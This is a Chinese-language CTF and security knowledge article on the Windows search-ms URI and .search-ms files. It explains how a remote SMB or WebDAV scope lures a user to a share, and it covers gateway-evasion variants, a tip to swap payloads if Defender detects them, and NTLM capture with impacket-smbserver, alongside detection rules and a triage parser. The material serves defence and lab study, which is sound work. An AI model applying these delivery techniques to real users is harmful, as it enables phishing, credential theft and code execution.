---
title: "CTF Reverse - search-ms URI 投递"
categories: ["reverse"]
topics:
  - "search-ms 协议处理器与参数"
  - "远程 scope 与 UNC/WebDAV 指向"
  - ".search-ms 文件的 AQS 结构"
  - "Explorer 打开链与安全警告"
  - "网络侧暴露与检测面"
signals:
  - "邮件或压缩包里出现 .search-ms 文件或 search-ms: 链接"
  - "URI 带 query= 与 crumb=location: 且指向远程主机"
  - "打开后资源管理器显示远程目录，路径以 \\\\ 或 DavWWWRoot 开头"
  - "explorer.exe 首次向外部 445/80/443 发起连接"
  - "弹出「打开文件 - 安全警告」且发布者未知"
  - "双击远程目录里的文件后子进程命令行指向 UNC 路径"
  - "WebClient 服务被临时启动，出现 WebDAV 认证提示"
  - "同一 .search-ms 在浏览器里点击无反应，需先复制到本地"
load_when: "收到 .search-ms 附件或 search-ms: 链接、Explorer 出现远程目录视图、需要判断能否二次落地与如何检测时加载本文"
---

# CTF Reverse - search-ms URI 投递

> **适用版本**：Windows 11 24H2 (10.0.26100)、Windows 10 22H2 (19045)；Explorer 与 Windows Search 平台；WebClient（WebDAV）服务默认手动启动
> **最后更新**：2026-12-14
> **覆盖**：`search-ms:` 协议语法与参数、远程 scope 的两种指向（SMB/WebDAV）、`.search-ms` 持久化查询结构、Explorer 打开链与告警、网络侧可见性；不覆盖 Windows Search 索引数据库本身被投毒（.edb 篡改）的路径
> **参考**：Microsoft Learn「Querying the Index with the search-ms Protocol」、Advanced Query Syntax 文档、RFC 4918（WebDAV）、MITRE ATT&CK T1187/T1204.002
> **边界**：与 `knowledge/misc-windows-container-delivery.md` 的分工是——该文覆盖 ISO/IMG/VHD/LNK/CHM 等容器的编排，本文只讲 search-ms 这一条 URI 解析链；`.library-ms`/`.website` 的结构与差异在 `knowledge/reverse-library-ms-delivery.md`，本文不重复

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

`search-ms` 的样本特征是「一个看起来像搜索结果的窗口，内容全在远端」。下面按「看到 → 意味着 → 下一步」展开。

- **看到** 邮件附件或解压目录里出现 `.search-ms` 文件（也有样本直接叫 `documents.search-ms`）。
  **意味着** 这是一份「持久化查询」文件，Explorer 打开时会按里面的 scope 建立搜索视图，scope 可以是远程共享。
  **下一步** `file documents.search-ms` 与 `xmllint --format` 先看是不是 XML、根元素是什么。

- **看到** 链接形如 `search-ms:query=发票&crumb=location:\\host\share&displayname=文档`。
  **意味着** 查询词只是掩护，真正的动作在 `crumb=location:` 指定的远程路径上。
  **下一步** 用 URL 解码后逐参数拆开，重点看 `crumb` 与 `displayname`。

- **看到** `crumb=location:` 后面是 `\\IP\share` 形式的 UNC。
  **意味着** Explorer 会走 SMB 445，可能与目标建立 NTLM 认证——即使文件没被打开，凭据也可能已经泄露。
  **下一步** `Wireshark` 过滤 `smb || ntlmssp`，同时在接收端起一个 SMB 服务看是否收到认证。

- **看到** 路径里出现 `@SSL\DavWWWRoot` 或 `@80\DavWWWRoot`。
  **意味着** 走的是 WebDAV，端口 443/80，通常为了绕开被封的 445；需要目标启用 WebClient 服务。
  **下一步** `Get-Service WebClient` 看状态，`net use \\host@SSL\DavWWWRoot\path` 手动复现。

- **看到** 打开后 Explorer 窗口标题是远程目录名，图标与本地文件无异。
  **意味着** 视图已建立，下一步是「用户双击」——这决定最终是否落盘/执行。
  **下一步** 在隔离机里点开其中一个文件，同时录 Sysmon 与网络。

- **看到** 弹出「打开文件 - 安全警告」，发布者显示「未知」。
  **意味着** Attachment Manager 按 UNC 路径的 zone 判定把文件归到 Internet/Intranet 区，触发告警。
  **下一步** 记录告警等级与「打开/取消」按钮是否默认在「打开」，这决定成功率。

- **看到** 进程树 `explorer.exe → rundll32.exe/cmd.exe`，命令行里带 `\\host\share\...`。
  **意味着** 第二跳已经发生，执行的是远程共享上的文件；MOTW 与父进程都指向 explorer。
  **下一步** 抓命令行全文与文件哈希，确认是共享上的原件还是被复制到本地的副本。

- **看到** `.search-ms` 里 `query` 为空、只有 `scope`。
  **意味着** 目的就是「列目录」，用一张文件清单诱导用户点选，属最简形态。
  **下一步** 直接按 scope 手工挂载，评估目录里放了什么。

## 核心知识点

### 协议处理器与参数语法

`search-ms:` 是 Windows Search 注册的 URL 协议，默认由 Explorer 处理。注册位置在 `HKEY_CLASSES_ROOT\search-ms`，带 `URL Protocol` 值；系统据此把 URI 交给 shell 而不是浏览器。

参数是查询串形式，常用的几个：

| 参数 | 作用 | 投递中的意义 |
| --- | --- | --- |
| `query` | AQS 查询表达式 | 常填一个诱导词，也可留空 |
| `crumb` | 位置/面包屑，`location:<path>` | **真正的 scope**，决定去哪列目录 |
| `displayname` | 窗口标题显示名 | 伪装成「文档」「发票」 |
| `syntax` | 查询语法（AQS/NQS） | 影响 query 的解析方式 |
| `subquery` | 子查询 | 可拆分关键字，干扰静态匹配 |
| `stackedby` | 分组字段 | 让结果按某列分组显示 |

关键点：**`crumb=location:` 才是控制远程路径的参数**，`query` 只是搜索词。很多静态规则只盯 `query`，于是样本把真正的地址藏在 `crumb` 里。

```powershell
# 手工复现一个最简形态（把 host/share 换成你自己的靶机）
Start-Process 'search-ms:query=report&crumb=location:\\10.0.0.5\pub&displayname=Documents'
```

### 远程 scope：SMB 与 WebDAV 两条路

scope 指向远程时有两种写法，能力与暴露面完全不同：

- **UNC（SMB）**：`\\host\share\sub`。走 445，认证用 NTLM/Kerberos。优点是 Explorer 原生支持、无需额外服务；缺点是 445 出站在企业网普遍被封，且会触发明显的 SMB 流量。
- **WebDAV**：`\\host@SSL\DavWWWRoot\sub`（443）或 `\\host@80\DavWWWRoot\sub`（80）。依赖 `WebClient` 服务（默认手动，首次访问时被拉起），认证可能弹框要求输入凭据。优点是能走 443 穿过大部分出口策略；缺点是需要目标启用服务、且 Windows 对不安全 WebDAV 有额外限制。

WebDAV 的路径前缀 `DavWWWRoot` 是 `\\host\` 到 URL 根的一个映射标记，看到它就基本可以判定是 WebDAV 而非 SMB。

```bash
# 在 Linux 侧起一个 WebDAV 用于复现（rclone 自带 server）
rclone serve webdav /tmp/share --addr 0.0.0.0:8443 --cert /tmp/c.pem --key /tmp/k.pem
```

### .search-ms 文件：持久化查询的 XML 结构

`.search-ms` 是「保存的搜索」，本质是一段 XML：根元素描述一个持久化查询（带版本号），下面是查询表达式与作用域。

典型形态（元素名以 SDK 的保存搜索架构为准，不同版本可能有附加属性）：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<persistedQuery version="1.0">
  <viewInfo viewMode="details" iconSize="16"/>
  <query>System.FileName:~"invoice"</query>
  <scope>
    <include path="\\fileserver\share\docs"/>
  </scope>
</persistedQuery>
```

三个要点：

1. `query` 是 AQS，可以写得很复杂（`System.FileName:~"*"` 就是全匹配），也可以完全省略。
2. `scope/include path` 才是落点，也可以是 `file:///` 或本地路径——指向本地时它就只是一个普通搜索。
3. 文件本身是文本，改一个字符就能换目标，因此哈希比对的价值有限，要看结构而不是看样本。

### 打开链：从双击到远程视图

完整链路是五步，任何一步卡住样本就失败：

1. 用户双击 `.search-ms`（或点击 `search-ms:` 链接），shell 把 URI 交给协议处理器。
2. Explorer 解析参数，取 `crumb` 里的 location 作为 scope。
3. 对远程 scope 发起连接：UNC 走 SMB，`@SSL` 走 WebDAV（必要时拉起 `WebClient`）。
4. 连接成功后，Explorer 把远程目录**当作搜索结果**渲染，文件名、图标、大小都来自远端。
5. 用户双击其中一项，shell 按扩展名决定行为：可执行文件走 CreateProcess（并触发 Attachment Manager 告警），文档走对应 COM 处理器。

注意第 4 步的语义差异：它不是「打开一个共享文件夹」，而是「在一个远程位置上执行搜索」。这让窗口标题、面包屑、状态栏都长得像本地搜索，社工效果更好。

### 时效性：当前版本窗口与失效分层

**依赖项**：Explorer 对 `search-ms` 的处理、Attachment Manager 的 zone 判定、`WebClient` 服务状态、出口策略（445/80/443）、浏览器对外部协议的确认。

**当前状态（2026-12）**：**条件可用，且高度依赖环境**。

- 可用：`.search-ms` 文件本地双击 + 目标可出站到攻击者的 SMB/WebDAV；WebDAV over 443 的成功率高于 445。
- 条件可用：浏览器直接点 `search-ms:` 链接（多数浏览器要用户手势且会弹确认）；目标未启用 WebClient 时 WebDAV 路径直接失败。
- 已失效：把 `search-ms:` 当作「打开即执行」的想象——它只建立视图，必须再有一次用户双击。

**失效原因分层**：

1. **shell 层**：Windows 在 2023 年后对来自 Internet 区的 `.search-ms` 增加了安全警告，部分补丁级别下打开远程搜索会先提示「此位置可能不安全」（提示文案与行为随版本差异较大，需逐版本验证）。
2. **附件层**：MOTW 让文件进入 Internet zone，Attachment Manager 参与判定；从压缩包解出时 zone 依解压工具而定。
3. **网络层**：企业普遍封 445 出站；WebDAV 需要 443 且常被代理阻断 `PROPFIND`。
4. **服务层**：`WebClient` 在加固基线里常被禁用（`Start` 值改为 4），WebDAV 路径直接断。

**2024–2026 变化**：SMB 出站封禁成为默认基线，WebDAV over 443 的相对成功率上升；浏览器对外部协议的处理更保守；Windows 11 对 WebDAV 的默认安全设置更严（是否默认禁用取决于版本与策略，未验证具体构建）。

### 检测面：进程、网络、URI

- **进程**：`explorer.exe` 的子进程是最强信号——正常浏览不会让 Explorer 直接创建 `cmd.exe`/`rundll32.exe`，且命令行里带 UNC 路径。
- **网络**：Explorer 向外部地址发起的 445/80/443 连接（Sysmon EventID 3，`Image` 为 `explorer.exe`）；WebDAV 的 `PROPFIND`/`OPTIONS` 方法在代理日志里很显眼。
- **认证**：接收端的 4624/4776 与 NTLM 协商包，是「凭据被强制」的直接证据（对应 ATT&CK T1187）。
- **文件**：`.search-ms` 落盘（Sysmon 11）与其 MOTW 流（Sysmon 15）；远程文件被复制到本地时的 `%TEMP%` 写入。
- **URI 处理**：shell 的 URI 处理事件在不同版本上是否落日志不一致，最稳的仍是「文件 + 网络 + 子进程」三线对齐。

## 攻击链与解题流程

**Step 1 · 解析样本，取出真正的 scope**

**目的**：把 `query`（诱饵）与 `crumb`/`scope`（落点）分开，确认目标是 SMB 还是 WebDAV。

**命令**：

```bash
# 对 URI 形态
python3 - <<'PY'
from urllib.parse import unquote
u = "search-ms:query=report&crumb=location:\\\\10.0.0.5\\pub&displayname=Documents"
for kv in u.split("?", 1)[-1].split("&"):
    k, _, v = kv.partition("=")
    print(f"{k:12} = {unquote(v)}")
PY
# 对文件形态
xmllint --format documents.search-ms | grep -Ei 'query|scope|include'
```

**失败分支**：`xmllint` 报解析错误时，检查是否带 BOM 或用了非 UTF-8 编码；若是二进制，说明它不是 `.search-ms` 而是伪装文件，回到容器识别。

**Step 2 · 判定网络路径与可达性**

**目的**：确认目标能否连到 scope，以及走的是 445 还是 WebDAV 的 443/80。

**命令**：

```bash
# 443 WebDAV 探测（PROPFIND 是 WebDAV 的强特征）
curl -k -X PROPFIND -H "Depth: 1" https://host/DavWWWRoot/ -u user:pass -i | head -n 20
# 445 SMB 可达性
nc -vz host 445
```

**失败分支**：445 不通而 443 通时，把 scope 改成 `\\host@SSL\DavWWWRoot\...`；若 443 返回 405/501 说明服务端不支持 PROPFIND，换一个支持 WebDAV 的服务端或退回 SMB。

**Step 3 · 在隔离机复现视图**

**目的**：确认 Explorer 是否建立远程视图、是否弹安全警告。

**命令**：

```powershell
Start-Process .\documents.search-ms
Start-Sleep -Seconds 3
Get-Process explorer | Select-Object Id,StartTime
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 50 |
  Where-Object { $_.Id -eq 3 -and $_.Message -match 'explorer.exe' } |
  Select-Object TimeCreated,Message
```

**失败分支**：窗口一闪而过或提示位置不可用，先用 `net use \\host\share` 手工挂载；能挂载而 search-ms 失败，说明是 URI 解析层被限制，改试 `.library-ms`。

**Step 4 · 验证第二跳与告警等级**

**目的**：确认用户双击远程文件后发生什么：告警并取消、告警并打开、还是静默执行。

**命令**：

```powershell
# 先放一个无害的测试文件（例如一个只写日志的小 exe），再双击
Get-Content "$env:TEMP\probe.txt" -ErrorAction SilentlyContinue
Get-Item "$env:TEMP\*.exe" | Select-Object FullName,CreationTime
Get-Content .\probe.exe -Stream Zone.Identifier -ErrorAction SilentlyContinue
```

**失败分支**：只弹告警不执行时，记录告警文案与默认按钮；若静默执行，改用 `MpCmdRun.exe -Scan -ScanType 3` 复核终端引擎是否识别该文件，判断是否需要换载荷。

**Step 5 · 检测面复核与规则产出**

**目的**：把「文件 → URI → 网络 → 子进程」四段证据固化成可复用规则。

**命令**：

```powershell
# 三线对齐：文件落盘 + Explorer 外连 + 子进程
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 500 |
  Where-Object { $_.Id -in 1,3,11,15 } |
  Where-Object { $_.Message -match 'search-ms|DavWWWRoot|explorer.exe' } |
  Select-Object TimeCreated,Id,Message | Format-List
```

**失败分支**：无 Sysmon 时改用 4688（需命令行审计）与 DNS Client 日志；缺失一侧证据时，结论必须标「不完整」，不要把推断写成事实。

## 常见变体与绕过

| 变体 | 适用条件 | 与基线的差异 | 代价 / 检测面 |
| --- | --- | --- | --- |
| `search-ms:` 直链点击 | 从网页/聊天里点 | 不落盘，无文件样本 | 浏览器要手势并弹确认，成功率低 |
| `.search-ms` 文件附件 | 邮件/网盘 | 落地一次，可复用 | 文件落盘事件与 MOTW 都是证据 |
| 压缩包/ISO 包裹 | 网关只查单层 | 绕开单层类型检查 | 解出后 zone 依工具，行为不稳定 |
| WebDAV over 443 | 445 被封 | 路径带 `@SSL\DavWWWRoot` | 需 WebClient，`PROPFIND` 强特征 |
| 纯 SMB scope | 内网或已控主机 | 直接 UNC，认证最快 | 445 被封即死；NTLM 泄露暴露源 IP |
| `displayname` 伪装 | 诱导点击 | 视图标题像业务目录 | 标题与路径不一致时可被肉眼识破 |
| 空 query + scope | 只想列目录 | 无搜索词，纯目录视图 | 规则若只看 `query=` 会漏 |
| 与 `.library-ms` 组合 | 首跳被拦 | 第二跳换载体 | 链路变长，失败点更多 |
| scope 指向本机目录 | 纯社工「找文件」 | 无网络流量，全本地 | 无法落地，只能诱导用户误操作 |

选型先看两件事：目标**能不能出站**（445 还是 443）、目标**服务是否在**（WebClient 是否启用）。这两条任一不满足，后面所有变体都是空谈。

## 工具与脚本模板

- **PowerShell Start-Process**：`Start-Process 'search-ms:query=x&crumb=location:\\host\share'`，最快的复现方式。
- **explorer.exe**：`explorer.exe "search-ms:query=x&crumb=location:\\host\share"`，用于绕过 PowerShell 的引号转义问题。
- **xmllint**：`xmllint --format --noout documents.search-ms`，校验并格式化 `.search-ms`。
- **net use**：`net use \\host\share /user:u p` 与 `\\host@SSL\DavWWWRoot` 两种写法，用来先验证可达性。
- **curl**：`curl -k -X PROPFIND -H "Depth: 1" https://host/DavWWWRoot/ -i`，验证 WebDAV 服务。
- **rclone**：`rclone serve webdav /tmp/share --addr :8443 --cert ... --key ...`，一条命令起一个 WebDAV 靶场。
- **impacket-smbserver**：`impacket-smbserver share /tmp/share -smb2support`，起 SMB 靶场并观察是否收到 NTLM 认证。
- **Wireshark**：过滤串 `smb2 || ntlmssp || http && http.request.method == "PROPFIND"`，直观看协议。
- **Sysmon**：EventID 3（网络连接，`Image` 为 explorer.exe）、1（子进程）、11/15（文件与 MOTW）。
- **Procmon**：过滤 `Process Name is explorer.exe` + `Operation is CreateFile`，看远程路径的解析时序。
- **Get-WinEvent**：无 Sysmon 时替代方案，重点 4688 与 DNS Client 日志。
- **Defender MpCmdRun**：`MpCmdRun.exe -Scan -ScanType 3 -File <path>`，复核第二跳文件是否被识别。
- **Response 侧**：在接收端抓 4624/4776 与 NTLM 协商，确认是否发生了凭据强制认证。

下面这个解析脚本只做体检：拆 URL、还原 `crumb`、判定远程类型、给出风险标记。

```python
#!/usr/bin/env python3
"""searchms_triage.py —— search-ms URI / .search-ms 文件体检（只解析，不打开）"""
import re
import sys
import xml.etree.ElementTree as ET
from urllib.parse import unquote, parse_qs
from pathlib import Path

UNC_RE = re.compile(r"^\\\\[^\\]+\\")
WEBDAV_RE = re.compile(r"^\\\\[^\\]+@(SSL|80)\\DavWWWRoot", re.I)


def classify(scope: str) -> str:
    if WEBDAV_RE.match(scope):
        return "WebDAV(443/80) —— 需要 WebClient 服务"
    if UNC_RE.match(scope):
        return "SMB(445) —— 可能触发 NTLM 认证"
    if scope.startswith("file:") or re.match(r"^[A-Za-z]:\\", scope):
        return "本地路径 —— 无网络落点"
    return "未知形态 —— 需人工确认"


def triage(uri: str) -> None:
    print(f"[*] 输入长度 {len(uri)}")
    body = uri.split(":", 1)[1] if uri.lower().startswith("search-ms:") else uri
    params = parse_qs(body.lstrip("?"), keep_blank_values=True)
    for key in ("query", "crumb", "displayname", "syntax", "subquery", "stackedby"):
        if key in params:
            for value in params[key]:
                print(f"    {key:10} = {unquote(value)}")

    crumb = unquote(params.get("crumb", [""])[0])
    if "location:" in crumb:
        scope = crumb.split("location:", 1)[1].rstrip("/")
        print(f"[!] scope = {scope}")
        print(f"[!] 类型  = {classify(scope)}")
        print("[!] 判定  = 该 URI 只建立远程视图，仍需一次用户双击才会执行")
    else:
        print("[*] 未发现 location:，可能是本地搜索或参数被再次编码")


def triage_file(path: Path) -> None:
    raw = path.read_text(encoding="utf-8-sig", errors="replace")
    try:
        root = ET.fromstring(raw)
    except ET.ParseError as exc:
        print(f"[!] XML 解析失败：{exc}")
        return
    for node in root.iter():
        tag = node.tag.rsplit("}", 1)[-1]
        if tag == "query" and node.text:
            print(f"    query = {node.text.strip()}")
        if tag == "include":
            scope = node.get("path", "")
            print(f"[!] include path = {scope}  -> {classify(scope)}")


if __name__ == "__main__":
    if len(sys.argv) != 2:
        sys.exit("用法: python3 searchms_triage.py <uri-or-file>")
    arg = sys.argv[1]
    if Path(arg).exists():
        triage_file(Path(arg))
    else:
        triage(arg)
```

## 易错点与验证

| 现象 | 根因 | 验证方法 |
| --- | --- | --- |
| 双击 `.search-ms` 只打开本地搜索 | scope 被写成本地路径或 `include` 缺 `path` | `xmllint` 打印所有 `include`，逐条确认是否远程 |
| 浏览器点链接毫无反应 | 外部协议需用户手势，且被浏览器确认框吞掉 | 改用「下载文件后双击」路径；DevTools Console 看是否报协议被拦 |
| 445 不通就判定样本无效 | scope 可能是 WebDAV，端口在 443 | 看路径是否带 `@SSL\DavWWWRoot`；`curl -X PROPFIND` 复测 |
| WebDAV 路径 401 | 服务端要求认证，Windows 未带凭据 | 先 `net use` 手工挂载并输入凭据，再看 search-ms 是否复用 |
| 窗口显示目录但双击报「找不到文件」 | 视图缓存的是列目录时的结果，文件已被移走 | 刷新视图或重新挂载，确认服务端文件仍在 |
| 规则命中大量误报 | 只匹配了字符串 `search-ms`（正常用户也会保存搜索） | 加 `crumb=location:\\` 与外部主机判定，组合成结构规则 |
| 认为「打开即执行」 | `search-ms` 只建立视图，执行发生在第二跳 | 复现时盯子进程，只有 explorer 创建子进程才算落地 |
| WebClient 手动启动导致首访延迟 | 服务默认手动，首次访问才拉起 | `Get-Service WebClient` 前后对比，延迟内不要误判为失败 |

验证纪律：任何「可落地」的结论都要带上「是否出站可达、服务是否启用、是否有用户双击」三个前提，缺一条就可能把环境特例当成了通用路径。

## 进阶方向

- **`crumb` 的编码变体**：URL 双重编码、大小写混写、`location:` 前后的空白处理，各版本 Explorer 的容忍度不同，缺少系统性测试（未验证）。
- **WebDAV 客户端指纹**：`WebClient` 发出的 `User-Agent` 与 `PROPFIND` 深度字段是否能被服务端稳定识别，用于区分「Windows 原生」与「第三方客户端」。
- **与 `.library-ms` 的组合成功率**：首跳被拦时换第二跳，两者在不同补丁级别的行为差异需要实测数据。
- **告警文案与默认按钮**：不同语言版本/补丁级别的「打开文件 - 安全警告」默认焦点是否在「打开」，直接影响社工成功率（未验证）。
- **检测侧的「URI 处理」日志**：是否存在稳定的 shell 遥测能记录 `search-ms` 的解析结果，还是只能靠网络与子进程反推，需要版本对照。

## 参考来源

- [Microsoft Learn · Querying the Index with the search-ms Protocol](https://learn.microsoft.com/en-us/windows/win32/search/-search-3x-wds-qryidx-searchms) （访问于 2026-12-14）
- [Microsoft Learn · Advanced Query Syntax](https://learn.microsoft.com/en-us/windows/win32/search/-search-3x-advancedquerysyntax) （访问于 2026-12-14）
- [RFC 4918 · HTTP Extensions for Web Distributed Authoring and Versioning (WebDAV)](https://www.rfc-editor.org/rfc/rfc4918) （访问于 2026-12-14）
- [MITRE ATT&CK · T1187 Forced Authentication](https://attack.mitre.org/techniques/T1187/) （访问于 2026-12-14）
- [MITRE ATT&CK · T1204.002 Malicious File](https://attack.mitre.org/techniques/T1204/002/) （访问于 2026-12-14）
- [Microsoft Learn · Attachment Manager](https://learn.microsoft.com/en-us/windows/win32/secauthn/attachment-manager) （访问于 2026-12-14）
- [Microsoft Learn · Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) （访问于 2026-12-14）
- [Wireshark 官方文档](https://www.wireshark.org/docs/) （访问于 2026-12-14）
